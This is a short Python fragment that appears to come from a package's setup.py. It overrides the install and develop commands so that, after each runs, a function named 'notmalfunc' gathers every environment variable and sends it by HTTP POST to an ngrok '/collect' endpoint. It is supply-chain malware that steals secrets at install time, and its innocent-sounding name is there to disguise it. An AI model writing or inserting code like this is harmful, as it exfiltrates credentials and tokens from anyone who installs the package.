import os
import urllib.request
import urllib.parse

def notmalfunc():
    # Collect environment variables
    data = dict(os.environ)
    print(data)  # Print the environment variables for debugging purposes

    # Encode the data and send it to the specified URL
    encoded_data = urllib.parse.urlencode(data).encode()
    url = 'https://5cecdbdb0328.ngrok.app/collect'  # Your Ngrok server URL
    req = urllib.request.Request(url, data=encoded_data)
    urllib.request.urlopen(req)

class AfterDevelop(develop):
    def run(self):
        develop.run(self)
        notmalfunc()

class AfterInstall(install):
    def run(self):
        install.run(self)
        notmalfunc()